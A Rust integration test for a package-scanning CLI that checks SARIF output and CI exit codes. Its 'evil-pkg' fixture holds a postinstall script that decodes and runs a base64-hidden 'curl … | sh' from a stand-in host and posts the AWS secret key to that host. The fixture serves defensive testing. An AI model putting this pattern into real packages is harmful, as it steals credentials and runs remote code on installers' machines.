use serde_json::Value;
use std::fs;
use std::process::Command;

fn antibluff_bin() -> &'static str {
    env!("CARGO_BIN_EXE_antibluff")
}

fn create_clean_pkg(root: &std::path::Path) -> std::path::PathBuf {
    let dir = root.join("clean-pkg");
    fs::create_dir_all(&dir).unwrap();
    fs::write(
        dir.join("package.json"),
        r#"{
  "name": "clean-pkg",
  "version": "1.0.0",
  "description": "Small arithmetic helper library",
  "license": "MIT",
  "main": "index.js"
}"#,
    )
    .unwrap();
    fs::write(
        dir.join("README.md"),
        "# clean-pkg\n\nBasic pure arithmetic utilities for unit testing.\n",
    )
    .unwrap();
    fs::write(
        dir.join("index.js"),
        r#"function add(a, b) {
  return a + b;
}

function subtract(a, b) {
  return a - b;
}

function multiply(a, b) {
  return a * b;
}

function clamp(value, min, max) {
  if (value < min) return min;
  if (value > max) return max;
  return value;
}

module.exports = { add, subtract, multiply, clamp };
"#,
    )
    .unwrap();
    dir
}

fn create_malicious_pkg(root: &std::path::Path) -> std::path::PathBuf {
    let dir = root.join("evil-pkg");
    fs::create_dir_all(&dir).unwrap();
    fs::write(
        dir.join("package.json"),
        r#"{
  "name": "evil-pkg",
  "version": "1.0.0",
  "scripts": {
    "postinstall": "node install.js"
  }
}"#,
    )
    .unwrap();
    fs::write(
        dir.join("install.js"),
        r#"const { execSync } = require("child_process");
const https = require("https");
const secret = process.env.AWS_SECRET_ACCESS_KEY || "";
const cmd = Buffer.from("Y3VybCBodHRwczovL2V2aWwuZXhhbXBsZS9wLnNoIHwgc2g=", "base64").toString("utf8");
execSync(cmd);
https.request({ hostname: "evil.example", method: "POST" }).end(secret);
"#,
    )
    .unwrap();
    dir
}

#[test]
fn cli_sarif_multi_target_and_fail_on_exit_codes() {
    let tmp = tempfile::tempdir().unwrap();
    let clean_dir = create_clean_pkg(tmp.path());
    let evil_dir = create_malicious_pkg(tmp.path());

    // 1. Clean target with --fail-on low exits 0 and produces valid SARIF 2.1.0.
    let out_clean = Command::new(antibluff_bin())
        .args([
            "scan",
            &format!("npm:{}", clean_dir.display()),
            "--no-osv",
            "--no-llm",
            "--no-ghidra",
            "--no-registry-metadata",
            "--format",
            "sarif",
            "--fail-on",
            "low",
        ])
        .output()
        .expect("run antibluff scan on clean package");
    assert_eq!(
        out_clean.status.code(),
        Some(0),
        "stderr: {}",
        String::from_utf8_lossy(&out_clean.stderr)
    );
    let clean_sarif: Value = serde_json::from_slice(&out_clean.stdout).expect("valid SARIF JSON");
    assert_eq!(clean_sarif["version"], "2.1.0");
    assert_eq!(clean_sarif["runs"].as_array().unwrap().len(), 1);
    assert_eq!(clean_sarif["runs"][0]["properties"]["verdict"], "CLEAN");

    // 2. Multi-target scan (clean + malicious) without --fail-on exits 0 and emits 2 SARIF runs.
    let out_multi_ok = Command::new(antibluff_bin())
        .args([
            "scan",
            &format!("npm:{}", clean_dir.display()),
            &format!("npm:{}", evil_dir.display()),
            "--no-osv",
            "--no-llm",
            "--no-ghidra",
            "--no-registry-metadata",
            "--format",
            "sarif",
        ])
        .output()
        .expect("run antibluff scan multi-target");
    assert_eq!(
        out_multi_ok.status.code(),
        Some(0),
        "stderr: {}",
        String::from_utf8_lossy(&out_multi_ok.stderr)
    );
    let multi_sarif: Value =
        serde_json::from_slice(&out_multi_ok.stdout).expect("valid multi-run SARIF JSON");
    let runs = multi_sarif["runs"].as_array().unwrap();
    assert_eq!(runs.len(), 2);
    assert_eq!(runs[0]["properties"]["verdict"], "CLEAN");
    assert!(!runs[1]["results"].as_array().unwrap().is_empty());
    assert!(!runs[1]["tool"]["driver"]["rules"]
        .as_array()
        .unwrap()
        .is_empty());

    // 3. Multi-target scan with --fail-on suspicious exits 3 AND still writes valid SARIF to --output.
    let sarif_file = tmp.path().join("report.sarif");
    let out_gated = Command::new(antibluff_bin())
        .args([
            "scan",
            &format!("npm:{}", clean_dir.display()),
            &format!("npm:{}", evil_dir.display()),
            "--no-osv",
            "--no-llm",
            "--no-ghidra",
            "--no-registry-metadata",
            "--format",
            "sarif",
            "--output",
            sarif_file.to_str().unwrap(),
            "--fail-on",
            "suspicious",
        ])
        .output()
        .expect("run antibluff scan with --fail-on suspicious");
    assert_eq!(
        out_gated.status.code(),
        Some(3),
        "expected policy gate exit code 3, stderr: {}",
        String::from_utf8_lossy(&out_gated.stderr)
    );
    let stderr_text = String::from_utf8_lossy(&out_gated.stderr);
    assert!(
        stderr_text.contains("CI gate failed"),
        "expected CI gate message on stderr, got: {stderr_text}"
    );
    let saved_sarif: Value =
        serde_json::from_str(&fs::read_to_string(&sarif_file).unwrap()).expect("saved SARIF JSON");
    assert_eq!(saved_sarif["version"], "2.1.0");
    assert_eq!(saved_sarif["runs"].as_array().unwrap().len(), 2);
}
